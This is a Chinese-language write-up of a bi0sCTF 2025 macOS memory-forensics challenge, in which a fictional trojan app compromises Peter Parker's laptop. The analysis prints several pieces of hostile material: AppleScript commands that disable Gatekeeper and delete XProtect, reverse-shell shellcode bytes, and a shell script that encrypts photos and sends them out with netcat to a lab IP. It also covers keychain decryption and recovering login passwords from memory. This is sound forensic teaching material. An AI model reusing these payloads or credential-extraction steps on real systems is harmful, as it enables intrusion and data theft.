# S4nct1m0ny Writeup — bi0sCTF 2025

## 题目信息
- 比赛：bi0sCTF 2025
- 类别：DFIR（macOS Memory Forensics）
- 分值：0
- 作者：gh0stkn1ght
- 官方 Writeup 来源：https://gh0stkn1ght.is-a.dev/posts/s4nct1m0ny/

## 题目背景
Peter Parker（蜘蛛侠）把性能出问题的笔记本送去维修，回来后发现被人做了手脚。本题给出一个 macOS 内存镜像 `.raw`（约 6.45 GB），要求分析被入侵的系统，回答 15 个问题，最终拼出 flag。

**证据文件信息：**
- MD5：`c962ed1ae53f2003658caa07d47d33eb`
- 证据文件密码：`TLaf.KdUxFz'So3z`
- 文件类型：`.raw`（macOS 内存转储，可用 hex 编辑器确认 magic）

---

## 总体解题思路
这是一个 Q&A 形式的 DFIR 题。需要：
1. 用 **Volatility 2**（macOS 插件）+ **Volatility 3** 分析内存镜像
2. 用 **strings + grep** 提取 Flock 聊天记录
3. 用 **chainbreaker** 解密 macOS Keychain
4. 用 **IDA Pro** 逆向 Mach-O 恶意样本
5. 综合分析回答 15 个问题，拼出最终 flag

下面逐题给出详细解题流程。

---

## Q1/15 — 系统的 OS 版本
**格式：** `OS_version_number`

### 解题流程
1. 用 Volatility 3 的 `banners.Banners` 插件提取内核 banner：
   ```
   vol -f chall.raw banners.Banners
   ```
2. 根据内核版本号搜索，对应 https://en.wikipedia.org/wiki/OS_X_El_Capitan
3. 也可用 Volatility 2 的 `mac_get_profile` 插件确定 profile（已知是 macOS）：
   ```
   python vol.py -f chall.raw --profile=MacOSElCapitan10_11_6x64 mac_get_profile
   ```

### 答案
```
OS_X_El_Capitan_10.11.6
```
（`macOS_El_Capitan_10.11.6` 也接受）

---

## Q2/15 — 系统的 hostname
**格式：** `hostname`

### 解题流程
Volatility 2 自带的 Mac 插件没有 hostname 提取功能。macOS 内核将 hostname 存在两个全局变量中：
- `_hostname` — 实际 hostname 字符串
- `_hostnamelen` — hostname 长度（32 位整数）

作者编写了自定义 Volatility 2 插件 `mac_get_hostname`，放在 `volatility/volatility/plugins/mac/` 下：

```python
import struct
import volatility.commands as commands
import volatility.utils as utils

class mac_get_hostname(commands.Command):

    def calculate(self):
        kernel_space = utils.load_as(self._config)
        profile = kernel_space.profile

        hostname_sym = profile.get_symbol("_hostname")
        hostnamelen_sym = profile.get_symbol("_hostnamelen")

        if hostname_sym is None or hostnamelen_sym is None:
            print "[!] Could not find _hostname or _hostnamelen symbols"
            return

        print "[*] Found _hostnamelen at: 0x{***REDACTED***}".format(hostnamelen_sym)
        print "[*] Found _hostname at: 0x{***REDACTED***}".format(hostname_sym)

        raw_len = kernel_space.read(hostnamelen_sym, 4)
        if raw_len is None or len(raw_len) < 4:
            print "[!] Could not read hostname length"
            return

        hostnamelen = struct.unpack('<I', raw_len)[0]
        print "[*] Hostname length: {0}".format(hostnamelen)

        if hostnamelen <= 0 or hostnamelen > 256:
            print "[!] Invalid hostname length: {0}".format(hostnamelen)
            return

        raw_hostname = kernel_space.read(hostname_sym, hostnamelen)
        if raw_hostname is None:
            print "[!] Could not read hostname string"
            return

        hostname = raw_hostname.rstrip('\x00')
        yield hostname

    def render_text(self, outfd, data):
        for hostname in data:
            outfd.write("Hostname: {0}\n".format(hostname))
```

**原理：** 用 profile 解析符号地址 → 读 4 字节小端 unsigned int 得到长度 → 按长度读 hostname 字符串 → 去掉 null 终止符。

### 输出
```
[*] Found _hostnamelen at: 0xffffff8015521a30
[*] Found _hostname at: 0xffffff8015521930
[*] Hostname length: 15
Hostname: Mac-Admin.local
```

### 答案
```
Mac-Admin.local
```

---

## Q3/15 — 初始感染系统的恶意应用
**格式：** `Appname`

### 解题流程
1. 用 Volatility 2 的 `mac_list_files` 遍历内存中的文件，在 Downloads 目录下发现可疑应用 `ImageEnhancePro.app`
2. 在 App Store 搜索到该应用
3. 用 [applescript-disassembler](https://github.com/Jinmo/applescript-disassembler) 反汇编 `main.scpt`

**反汇编结果中的恶意行为指标：**

1. **伪造 Adobe Flash 更新弹窗**（Flash 自 2020 年已废弃，图像编辑应用不会用此弹窗，模仿 Shlayer 木马手法）：
   - `PushLiteral 0` → "Adobe Flash Update Required\n\nPlease install the latest update to continue."
   - `MessageSend` → 显示对话框

2. **禁用 Gatekeeper**（`spctl` 控制 Gatekeeper，合法应用绝不会静默禁用）：
   - `PushLiteral 9` → `spctl --master-disable`
   - `MessageSend` → `syso-exec`

3. **篡改 XProtect**（删除 Apple 内置的恶意软件定义文件）：
   - `PushLiteral` → `sudo rm -f /System/Library/CoreServices/XProtect.bundle/Contents/Resources/XProtect.plist`
   - `MessageSend` → `syso-exec`

4. **访问 Bundle 路径并提取 Payload**：
   - `MakeObjectAlias` → `Contents/Resources/preview`
   - `GetData` → 存入变量 `venomPath`（变量名暗示隐藏 payload，后续通过 `syso-exec` 执行）

### 答案
```
ImageEnhancePro.app
```

---

## Q4/15 — 用于下载恶意应用的应用
**格式：** `Appname`

### 解题流程
1. 从 `pslist` 输出看到 Safari 正在运行：
   ```
   0xff80262f8798  Safari  515     501     20      2025-06-07 02:24:43.552119      1
   ```
2. 恶意应用 `ImageEnhancePro.app` 在 Downloads 目录，检查 Safari 下载历史
3. dump `History.db`（vnode `0xffffff802706b1e0`，路径 `/Users/admin/Library/Safari/History.db`）
4. 用 DB Browser for SQLite 打开，浏览 `history_items` 表，发现下载了 Flock（通信应用），DMG 路径：
   ```
   0xffffff802bb215a0 /Users/admin/Downloads/Flock-macOS-2.2.513.dmg
   ```
5. dump `Downloads.plist`（`/Users/admin/Library/Safari/Downloads.plist`）确认：
   ```
   python vol.py -f chall.raw --profile=MacOSElCapitan10_11_6x64 mac_dump_file
   # Wrote 3037 bytes to Downloads.plist from vnode at address ffffff802f9d84b0
   ```
6. 文件类型为 `Apple binary property list`，用 `plutil` 转 XML：
   ```
   plutil -convert xml1 Downloads.plist -o output.plist
   ```
   或用 Python `plistlib`：
   ```python
   import plistlib
   with open("Downloads.plist", "rb") as f:
       data = plistlib.load(f)
   with open("output.plist", "wb") as f:
       plistlib.dump(data, f, fmt=plistlib.FMT_XML)
   ```
7. XML 中 `DownloadEntryURL` 字段显示文件来自 Flock 内容服务器：
   ```
   https://fs.flockusercontent.com/667148/ab3908f17491315471862a59?response-content-disposition=attachment%3Bfilename*%3DUTF-8%27%27ImageEnhancePro.zip...
   ```
   - `DownloadEntryPath`: `~/Downloads/ImageEnhancePro.zip.download/ImageEnhancePro.zip`
   - `DownloadEntryPostPath`: `~/Downloads/ImageEnhancePro.app`

### 答案
下载由 **Safari** 完成（从 Flockusercontent URL 通过 Safari 的 Downloads.plist 确认）。

---

## Q5/15 — 发送恶意应用的 Flock 账号用户名和邮箱
**格式：** `Username_email`

### 解题流程
1. Flock 消息存储在内存中。用 `strings` + `grep` 从整个内存镜像提取：
   ```
   strings chall.raw | grep flockMessages > chats.json
   ```
2. 格式化为 JSON，读取 `"text":` 字段
3. 发现 Eddie Brock（已与 Venom 共生）发送的消息，分享 "PhotoProEnhancer.app" / "ImageEnhancePro.app"：
   > "...I'm sharing a tool I've been using to up my photography game: PhotoProEnhancer.app...Catch you later (or not), — Eddie Brock"
4. 附件确认：`ImageEnhancePro.zip`（size 98438, id `667148/ab3908f17491315471862a59`），托管在 `https://f.flockusercontent3.com/667148/ab3908f17491315471862a59`
5. 利用 **IndexedDB** 查找发送者邮箱，发现 `hecoj34842@eduhed.com` 不属于其他团队成员
6. 通过将该邮箱加入团队确认为 Eddie Brock
7. 从其他邮箱模式推断 `Hecoj34842` 是用户名

### 答案
```
Hecoj34842_hecoj34842@eduhed.com
```

---

## Q6/15 — 建议维修的用户、维修服务名、Flock 频道
**格式：** `User-Name_email_Place_Channel:_Name`

### 解题流程
1. 继续分析 Flock 消息 JSON（来自 `strings | grep flockMessages`）
2. 在频道 `867b48b3f94649008358037031d96778@groups.go.to`（频道名 "Spiderman: Menace"，开放频道）找到对话：
   - Peter (`k47pkcc74p5lb5lk@go.to`)："my laptop's been a nightmare lately... Does anyone know a good tech guy?"
   - Robbie (`9dm99teajkdad949@go.to`)："I know a reliable IT service in Midtown... You really need to get those photos to Jonah soon."
   - Peter："Thanks, Robbie, that sounds perfect. I'll reach out to TechFix Solutions right away..."
3. 用 [dfindexeddb](https://github.com/google/dfindexeddb) 解析 IndexedDB，解析 JID → 用户信息：
   ```json
   {
     "jid": "9dm99teajkdad949@go.to",
     "name": "Robbie Robertson",
     "chatName": "Robbie R",
     "email": "jefoyil452@baxima.com"
   }
   ```
4. 通过 `<flockml>` 模式交叉确认：
   ```xml
   <flockml>Hello Peter! Jefoyil452 just joined Flock.<br/>Why don't you <action id='hi' type='sendEvent'>say Hi</action>...</flockml>
   ```

### 答案
```
Robbie-Robertson_jefoyil452@baxima.com_TechFix_Spiderman:_Menace
```

---

## Q7/15 — 系统登录凭据
**格式：** `username:password`

### 解题流程
- 不要暴力破解 hash（CTF hint 已说明此方法错误）
- 利用 Mac OS X `LoginWindow.app` 的安全缺陷：用户凭据（用户名/密码）在认证后**未从内存中正确清除**（参考 https://seclists.org/bugtraq/2008/Feb/442）
- `loginwindow` 不会在登录认证后清除用户提供的密码，整个会话期间都保留在内存中
- `loginwindow` 运行为：
  ```
  /System/Library/CoreServices/loginwindow.app/Contents/MacOS/loginwindow
  console
  ```
- 参考 https://faculty.nps.edu/ncrowe/oldstudents/icdf2c17_leopard.htm：在内存镜像中搜索 `longname`，只有 10 处出现，滚动到第 9 处即可看到密码（hex 编辑器中查看）

### 答案
```
admin:!_L0v3_U%3000
```

---

## Q8/15 — Peter Parker 的 iCloud 账号邮箱和密码
**格式：** `email:password`

### 解题流程
1. macOS 用 **Keychain Access** 管理密码。两个 keychain 文件：
   - `login.keychain` → vnode `0xffffff802d714960`，路径 `/Users/admin/Library/Keychains/login.keychain`
   - `system.keychain` → vnode `0xffffff802243fe10`，路径 `/Library/Keychains/System.keychain`
2. 用 Volatility 2 的 `mac_dump_file` dump 两个文件
3. 用 [chainbreaker](https://github.com/n0fate/chainbreaker)（n0fate 开发）解锁 `.keychain`，使用已知登录密码 `!_L0v3_U%3000`（不需要 master key）：
   ```
   chainbreaker --dump-all login.keychain --password '!_L0v3_U%3000' | grep iCloud
   ```
4. 输出：
   ```
   [-] Print Name: b'iCloud - peter.parker@icloud.com'
   [-] Service: b'iCloud - peter.parker@icloud.com'
   [-] Password: Spidey_iCloud_123
   ```

### 答案
```
peter.parker@icloud.com:Spidey_iCloud_123
```

---

## Q9/15 — Gmail keychain 记录的 master key、db key、record key 和 SSGP label
**格式：** `masterkey_dbkey_recordkey_SSGP-label`

### 解题流程
需要深入理解 macOS `.keychain` 文件结构，参考论文 ["Keychain Analysis with Mac OS X Memory Forensics"](https://repo.zenk-security.com/Forensic/Keychain%20Analysis%20with%20Mac%20OS%20X%20Memory%20Forensics.pdf)。

**关键术语：**
- `.keychain` 使用 Apple Database 格式（header、schema、tables）。凭据存储在 `CSSM_DL_DB_INTERNET_PASSWORD` 表（Gmail 是互联网账号）
- **Master Key**：24 字节（0x18）密钥，macOS Lion+ 存在于 `securityd` 进程的 `MALLOC_TINY` 内存区域（1MB chunk）。由用户登录密码（如 `!_L0v3_U%3000`）通过 PBKDF2 派生，或用 Volatility 的 `mac_keychaindump` 从内存直接提取。0x18 字节长，通过校验 keychain 文件签名验证
- **Database Key**：24 字节密钥，存储在 `CSSM_DL_DB_RECORD_METADATA` 表的 `DbBlob` 记录中。用 master key 通过 Triple DES (3DES) CBC 模式 PKCS#1 padding 加密。`DbBlob` 结构含 salt、IV 和加密的 database key
- **Record Key**：24 字节密钥，在 `CSSM_DL_DB_SYMMETRIC_KEY` 表的 `KeyBlob` 记录中。用 database key 加密（3DES, CBC, PKCS#1）。需两次解密：先用固定 IV（`magicCmsIv`: `4adda22c79e82105`），再用 `KeyBlob` 自己的 IV，并反转第一次输出的 octets
- **SSGP Label**：16 字节标识符，签名标记为 `ssgp`，在 `KeyBlob` 和 `DataBlob` 记录中。将 record key 链接到 `CSSM_DL_DB_INTERNET_PASSWORD` 表中的用户凭据

**方法：** 由于已知登录密码，作者修改了 `chainbreaker.py` 脚本以打印所有密钥和 SSGP label。关键逻辑：

```python
KEYLEN = 24
MAGIC_CMS_IV = unhexlify('4adda22c79e82105')

# 从密码生成 master key（PBKDF2, 1000 iterations, salt 来自 DbBlob）
def _generate_master_key(self, pw):
    return str(PBKDF2(pw, str(bytearray(self.dbblob.Salt)), 1000, Chainbreaker.KEYLEN))

# 提取 DB (wrapping) key — 用 master key + DbBlob.IV 解密 DbBlob 密文
def _find_wrapping_key(self, master):
    ciphertext = self.kc_buffer[self.base_addr + self.dbblob.StartCryptoBlob:
                               self.base_addr + self.dbblob.TotalLength]
    plain = Chainbreaker._kcdecrypt(master, self.dbblob.IV, ciphertext)
    dbkey = plain[:Chainbreaker.KEYLEN]
    return dbkey

# Record key (KeyBlob) 解密 — 两遍：先 MAGIC_CMS_IV，再自身 IV，反转 octets
@staticmethod
def keyblob_decryption(encryptedblob, iv, dbkey):
    plain = Chainbreaker._kcdecrypt(dbkey, Chainbreaker.MAGIC_CMS_IV, encryptedblob)
    if plain.__len__() == 0: return ''
    revplain = ''
    for i in range(32):
        revplain += plain[31 - i]
    plain = Chainbreaker._kcdecrypt(dbkey, iv, revplain)
    keyblob = plain[4:]
    if len(keyblob) != Chainbreaker.KEYLEN: return ''
    return keyblob
```

**修改后的 chainbreaker 输出：**
```
[+] Master Key: 2c1f42204086006d6739c650bcb64bcd4e8942b4308f4377
[+] DB Key: 4fac89ac4d2c7c59b7e55fc08aa92b43bdd3924c817a446b
```
```
[-] Account: peter.parker@dailybugle.com
[-] Service: Gmail - peter.parker@dailybugle.com
[-] Password: WebSlinger2025!
[-] SSGP Label: ed0de6b1805158208ad272a7ec57f727
[-] Record DBKey: b508c427e0bbbfacf7c41e4109177712388daa47e331e262
```

**各项分解：**
- Master Key: `2c1f42204086006d6739c650bcb64bcd4e8942b4308f4377`
- DB Key: `4fac89ac4d2c7c59b7e55fc08aa92b43bdd3924c817a446b`
- Record Key: `b508c427e0bbbfacf7c41e4109177712388daa47e331e262`
- SSGP Label: `ed0de6b1805158208ad272a7ec57f727`
- （Gmail 账号 = `peter.parker@dailybugle.com`，密码 = `WebSlinger2025!`）

### 答案
```
2c1f42204086006d6739c650bcb64bcd4e8942b4308f4377_4fac89ac4d2c7c59b7e55fc08aa92b43bdd3924c817a446b_b508c427e0bbbfacf7c41e4109177712388daa47e331e262_ed0de6b1805158208ad272a7ec57f727
```

---

## Q10/15 — 恶意应用执行的二进制文件名及其 SHA-256 哈希
**格式：** `binaryname_binaryhash`

### 解题流程
1. 从 Q3 对 `ImageEnhancePro.app` 的 `main.scpt` 反汇编分析：脚本从 `ImageEnhancePro.app/Contents/Resources/` 获取名为 `preview` 的文件，通过 `syso-exec` 执行，存为 `venomPath`
2. 因此 `preview` 是恶意应用执行的二进制文件
3. 计算 `preview` 二进制文件的 SHA-256 哈希

### 答案
```
preview_***REDACTED***
```
（SHA-256 哈希为 64 位十六进制字符，已脱敏）

---

## Q11/15 — 攻击者连接的 IP 地址和端口
**格式：** `ipaddress:port`

### 解题流程
恶意二进制 `preview` 是 Mach-O 可执行文件：
```bash
$ file preview
preview: Mach-O 64-bit executable x86_64
```

**在 IDA Pro 中逆向 `preview`（main @ 0x100001D80）的执行流程：**

- **Stage 0 — 初始化**：CLI 参数存入静态变量；Swift runtime 初始化；嵌入的大型 payload（34,536 字节，gzip magic `1f 8b`）加载在 `0x1000099E0`，含文件名 `reverse_shell_encrypted`；request 变量设为 31（`PT_DENY_ATTACH`）

- **Stage 1 — 反调试 (`sub_100005420`)**：调用 `ptrace(PT_DENY_ATTACH, 0, 0, 0)`，PT_DENY_ATTACH = 31。检测到调试器则退出。需绕过/patch：
  ```c
  bool anti_debug_check() {
      return ptrace(31, 0, 0, 0) != -1;
  }
  ```

- **Stage 2 — SIP 检查 (`sub_100005470`)**：创建 NSTask；解密命令路径 → `/usr/bin/csrutil`；解密参数 → `status`；运行 `/usr/bin/csrutil status`；检查输出是否含 `enabled`；SIP 启用则退出

- **Stage 3 — Hardware UUID 提取 (`sub_100002930`)**：运行 `/usr/sbin/system_profiler SPHardwareDataType`；解析输出中的 `Hardware UUID:`；提取 UUID 值。用途：机器特定的解密密钥

- **Stage 4 — Gzip 解压 (`sub_1000030E0`)**：用 gunzip 解压嵌入的 34KB payload；写入 `/tmp/decompressed_payload`

- **Stage 5 — SHA-256 派生 (`sub_1000042B0`)**：运行 `/usr/bin/shasum -a 256 <<< "Hardware-UUID"` → 返回 Hardware UUID 的 SHA-256 哈希（解密密钥）

- **Stage 6 — Payload 解密 (`sub_100004B40`)**：用 SHA-256 哈希作为加密密钥；调用 `/usr/bin/openssl` 配合 `dgst`/`-md5`

- **Stage 7 — 额外加密层 (`sub_100004320`)**：基于 MD5 的操作 → 最终可执行 payload

- **Stage 8 — Payload 写入与执行**：
  - 输出路径（解密后）：`/tmp/com.apple.updatesvc`（伪装为 Apple 服务）
  - 写入解密 payload 到 `/tmp/com.apple.updatesvc`
  - 设为可执行：`/bin/chmod +x /tmp/com.apple.updatesvc`
  - 启动 `/tmp/com.apple.updatesvc`（两次，用于持久化），退出码 0

**XOR 解密** — 所有加密字符串使用硬编码 key `gh057_kn1gh7` 简单 XOR：
```python
def xor_decrypt(hex_string, key="gh057_kn1gh7"):
    data = bytes.fromhex(hex_string)
    key_bytes = key.encode('utf-8')
    result = []
    for i in range(len(data)):
        result.append(data[i] ^ key_bytes[i % len(key_bytes)])
    return bytes(result).decode('utf-8')
```

**加密字符串解密表（hex → 解密后）：**

| 用途 | 加密 Hex | 解密结果 |
|---|---|---|
| System Profiler | `481d4347182c09075f481b4e141c5558682f1901570e045215` | `/usr/sbin/system_profiler` |
| Hardware Type | `34387854453b1c0f43022c561309644c473a` | `SPHardwareDataType` |
| UUID Identifier | `2f094251403e190b11323d7e23` | `Hardware UUID` |
| Hash Tool | `481d4347183d02001e140056141d5d` | `/usr/bin/shasum` |
| Hash Algorithm | `555d06` | `256` |
| Crypto Tool | `481d4347183d02001e081852091b4359` | `/usr/bin/openssl` |
| Crypto Op | `030f4341` | `dgst` |
| Hash Type | `4a055400` | `-md5` |
| Output File | `481c5d45183c04031f0618470b0d1e40473b0a1a54141e54` | `/tmp/com.apple.updatesvc` |
| Decompressed Path | `481c5d45183b0e0d5e0a1845021b435053001b0f480b075603` | `/tmp/decompressed_payload` |
| Decompressor | `481d4347183d02001e001d591d0140` | `/usr/bin/gunzip` |
| SIP Check Tool | `481d4347183d02001e041b45121c5959` | `/usr/bin/csrutil` |
| SIP Status | `141c5141422c` | `status` |
| SIP Enabled | `020651575b3a0f` | `enabled` |
| Permission Tool | `480a595b183c03035e03` | `/bin/chmod` |
| Permission Flag | `4c10` | `+x` |

**Payload 分析 — `com.apple.updatesvc`（解密后的 reverse shell loader）：**
```
Type: Mach-O 64-bit executable x86_64
Size: 17,204 bytes (0x4334)
MD5: b79b2cb56b00cfdb7e046858afc51449
SHA-256: ***REDACTED***
```
入口 `start` @ 0x100000C70 → `_main` @ 0x100000CB0。是一个 **shellcode loader**：
1. 分配 8,201 字节栈缓冲：`_BYTE __dst[8201];`
2. `memcpy(__dst, "\xB8a", sizeof(__dst));` — 复制 8,201 字节嵌入 shellcode（起始 `B8 61`，`B8` = `MOV EAX, imm32`）
3. `v5 = mmap(0, 0x2028, 7, 4098, -1, 0);` — RWX (PROT_READ|PROT_WRITE|PROT_EXEC=7)，MAP_PRIVATE|MAP_ANONYMOUS (4098) — DEP 绕过
4. `__inline_memcpy_chk(v5, __dst, 8201);` — 复制 shellcode 到可执行内存
5. `v5();` — 作为函数指针执行 shellcode（reverse shell）

**Shellcode hexdump（起始文件偏移 ~0xF2C）：**
```
B8 61 00 00 02 6A 02 5F 6A 01 5E 48 31 D2 0F 05
49 89 C4 48 89 C7 B8 62 00 00 02 48 31 F6 56 48
BE 02 00 11 5C C0 A8 19 03 56 48 89 E6 6A 10 5A
0F 05 4C 89 E7 B8 5A 00 00 02 48 C7 C6 02 00 00
00 0F 05 B8 5A 00 00 02 48 C7 C6 01 00 00 00 0F
05 B8 5A 00 00 02 48 C7 C6 00 00 00 00 0F 05 48
31 C0 B8 3B 00 00 02 E8 09 00 00 00 2F 62 69 6E
2F 73 68 00 00 5F 48 31 D2 52 57 48 89 E6 0F 05
```

**从 shellcode 提取 IP/Port：**
- `B8 62 00 00 02` = `MOV EAX, 0x2000062` = macOS connect() syscall
- `48 BE 02 00 11 5C C0 A8 19 03` = `MOVABS RSI, imm64`（加载 8 字节 `sockaddr_in` 结构）
- 8 字节 `02 00 11 5C C0 A8 19 03` 解码：
  - `sin_family`（小端，字节 0-1）：`02 00` = 0x0002 = **AF_INET** (IPv4)
  - `sin_port`（大端/网络序，字节 2-3）：`11 5C` = 0x115C = **4444** 十进制
  - `sin_addr`（大端，字节 4-7）：`C0 A8 19 03` = **192.168.25.3**

**Python 自动提取脚本：**
```python
def extract_ip_port_from_shellcode(shellcode_hex):
    shellcode = bytes.fromhex(shellcode_hex.replace(' ', ''))
    for i in range(len(shellcode) - 9):
        if shellcode[i:i+2] == b'\x48\xbe':
            sockaddr_bytes = shellcode[i+2:i+10]
            sin_family = int.from_bytes(sockaddr_bytes[0:2], 'little')
            sin_port = int.from_bytes(sockaddr_bytes[2:4], 'big')
            ip_octets = sockaddr_bytes[4:8]
            ip_address = '.'.join(str(octet) for octet in ip_octets)
            if sin_family == 2:  # AF_INET
                return ip_address, sin_port
    return None, None
# 输出: IP Address: 192.168.25.3, Port: 4444
```

### 答案
```
192.168.25.3:4444
```

---

## Q12/15 — Payload 解密密钥、IV 和压缩方法
**格式：** `key_iv_compression`

### 解题流程
1. 从 Q11 分析：payload 解密密钥和 IV 由设备的 `Hardware-UUID` 派生（每设备唯一）
2. Hardware-UUID 从 Volatility 2 的 `mac_list_files` 输出中的 keychain 文件路径中找到。在 `~/Library/Keychains` 下，UUID 是目录名的一部分：
   ```
   0xffffff80247d4000 /Users/admin/Library/Keychains/564D245B-513D-024D-D236-4BF7887A32FC/keychain-2.db-wal
   ```
   → Hardware-UUID = `564D245B-513D-024D-D236-4BF7887A32FC`
3. 从 `preview` 二进制分析：
   - **Key**：Hardware-UUID 的 SHA-256 哈希
   - **IV**：Hardware-UUID 的 MD5 哈希
   - **Compression**：gzip（magic bytes `1f 8b`）

### 答案
```
***REDACTED***_0878db6e1ec69f91623fa63250e8fc3b_gzip
```
（Key 为 SHA-256 哈希，已脱敏；IV 为 MD5 哈希 `0878db6e1ec69f91623fa63250e8fc3b`）

---

## Q13/15 — 解密 payload 写入路径及其 SHA-256 哈希
**格式：** `/binary/path_hash`

### 解题流程
1. 从 Q11 对 `preview` 二进制的分析：解密 payload 写入路径 `/tmp/com.apple.updatesvc`（从 XOR 加密字符串 `481c5d45183c04031f0618470b0d1e40473b0a1a54141e54` 用 key `gh057_kn1gh7` 解密；伪装为合法 Apple 服务）
2. 解密 payload (`com.apple.updatesvc`) 元数据：
   - SHA-256：***REDACTED***
   - MD5：`b79b2cb56b00cfdb7e046858afc51449`
   - Size：17,204 bytes

### 答案
```
/tmp/com.apple.updatesvc_***REDACTED***
```
（SHA-256 哈希已脱敏）

---

## Q14/15 — 被攻击者渗出的文件名
**格式：** `File names in ascending order, separated by commas`

### 解题流程
1. 解密 reverse shell payload 建立连接后，在 `/tmp` 下查找（解密 payload/shellcode loader 写入的位置），发现可疑 shell 脚本 `dubvm20.sh`
2. `dubvm20.sh` 内容：
   ```sh
   cd /users/admin/Pictures/spidey
   zip /tmp/pics.zip *.jpeg
   openssl enc -aes-256-cbc -salt -in /tmp/pics.zip -out /tmp/pics.enc -k w3_4r3_v3n0m
   cat /tmp/pics.enc| nc 192.168.25.3 9999
   ```
3. 攻击者渗出 `/users/admin/Pictures/spidey` 下所有 `*.jpeg` 文件：打包为 `pics.zip`（存入 `/tmp`），用 `openssl enc -aes-256-cbc -salt ... -k w3_4r3_v3n0m` 加密，再通过 netcat 发送到 `192.168.25.3` 端口 `9999`
4. 在 `/tmp` 下找到 `pics.zip`，用 Volatility 2 的 `mac_dump_file` dump：
   ```
   Wrote 59482 bytes to pics.zip from vnode at address ffffff8028692870
   ```
5. 解压 `pics.zip` → 揭示渗出文件：`700.jpeg`、`778.jpeg`、`779.jpeg`、`780.jpeg`

### 答案
```
700.jpeg,778.jpeg,779.jpeg,780.jpeg
```

---

## Q15/15 — 渗出数据的加密密钥和渗出端口（最终题）
**格式：** `key:port`

### 解题流程
从 Q14 分析的 `dubvm20.sh` 脚本：
- 加密密钥：`w3_4r3_v3n0m`（`openssl enc -aes-256-cbc -salt` 的 `-k` 参数）
- 渗出端口：`9999`（netcat 目标端口：`cat /tmp/pics.enc | nc 192.168.25.3 9999`）

### 答案
```
w3_4r3_v3n0m:9999
```

---

## 最终 Flag

完成所有 15 个问题后，获得最终 flag（已脱敏）：

```
***REDACTED***
```

> "Remember: With great power comes great responsibility."

---

## 所有答案速查表

| 题号 | 答案 |
|---|---|
| Q1 | `OS_X_El_Capitan_10.11.6` |
| Q2 | `Mac-Admin.local` |
| Q3 | `ImageEnhancePro.app` |
| Q4 | Safari（通过 Safari 的 Downloads.plist 从 flockusercontent.com 下载确认） |
| Q5 | `Hecoj34842_hecoj34842@eduhed.com` |
| Q6 | `Robbie-Robertson_jefoyil452@baxima.com_TechFix_Spiderman:_Menace` |
| Q7 | `admin:!_L0v3_U%3000` |
| Q8 | `peter.parker@icloud.com:Spidey_iCloud_123` |
| Q9 | `2c1f42204086006d6739c650bcb64bcd4e8942b4308f4377_4fac89ac4d2c7c59b7e55fc08aa92b43bdd3924c817a446b_b508c427e0bbbfacf7c41e4109177712388daa47e331e262_ed0de6b1805158208ad272a7ec57f727` |
| Q10 | `preview_***REDACTED***` |
| Q11 | `192.168.25.3:4444` |
| Q12 | `***REDACTED***_0878db6e1ec69f91623fa63250e8fc3b_gzip` |
| Q13 | `/tmp/com.apple.updatesvc_***REDACTED***` |
| Q14 | `700.jpeg,778.jpeg,779.jpeg,780.jpeg` |
| Q15 | `w3_4r3_v3n0m:9999` |
| **Flag** | `***REDACTED***` |

---

## 关键工具与工件总结

### 工具
- **Volatility 2 插件**：`mac_get_profile`、`mac_list_files`、`mac_dump_file`、`mac_get_hostname`（自定义）、`mac_keychaindump`（从内存提取 master key）
- **Volatility 3 插件**：`banners.Banners`
- **自定义工具/脚本**：自定义 `mac_get_hostname` Volatility 2 插件；修改版 `chainbreaker.py`
- **第三方工具**：[chainbreaker](https://github.com/n0fate/chainbreaker)（keychain 解密，n0fate 开发）、[applescript-disassembler](https://github.com/Jinmo/applescript-disassembler)、[dfindexeddb](https://github.com/google/dfindexeddb)、IDA Pro（反汇编/反编译）、DB Browser for SQLite、hex 编辑器、`plutil`、`plistlib`
- **CLI 工具**：`strings`、`grep`、`file`、`unzip`、Python（struct, plistlib, PBKDF2, pyDes/TripleDES, hashlib）
- **关键参考论文**：["Keychain Analysis with Mac OS X Memory Forensics"](https://repo.zenk-security.com/Forensic/Keychain%20Analysis%20with%20Mac%20OS%20X%20Memory%20Forensics.pdf)

### 内存镜像中的关键文件路径
- `/Users/admin/Library/Safari/History.db`（vnode `0xffffff802706b1e0`）
- `/Users/admin/Library/Safari/Downloads.plist`
- `/Users/admin/Downloads/Flock-macOS-2.2.513.dmg`（vnode `0xffffff802bb215a0`）
- `/Users/admin/Downloads/ImageEnhancePro.app`
- `/Users/admin/Library/Keychains/login.keychain`（vnode `0xffffff802d714960`）
- `/Library/Keychains/System.keychain`（vnode `0xffffff802243fe10`）
- `/Users/admin/Library/Keychains/564D245B-513D-024D-D236-4BF7887A32FC/keychain-2.db-wal`（vnode `0xffffff80247d4000`）— 含 Hardware-UUID
- `/tmp/com.apple.updatesvc`（解密 payload / shellcode loader）
- `/tmp/decompressed_payload`
- `/tmp/pics.zip`（vnode `0xffffff8028692870`）、`/tmp/pics.enc`、`/tmp/dubvm20.sh`
- `/users/admin/Pictures/spidey/*.jpeg`

### 关键常量
- XOR key：`gh057_kn1gh7`（字符串混淆）
- `magicCmsIv` / `MAGIC_CMS_IV`：`4adda22c79e82105`（keychain record key 解密用固定 IV）
- Hardware-UUID：`564D245B-513D-024D-D236-4BF7887A32FC`
- 证据文件密码：`TLaf.KdUxFz'So3z`
- 登录密码：`!_L0v3_U%3000`

### 恶意 C2 / 渗出信息
- Reverse shell 目标：`192.168.25.3:4444`
- 渗出目标：`192.168.25.3:9999`
- 渗出加密密钥：`w3_4r3_v3n0m`（AES-256-CBC）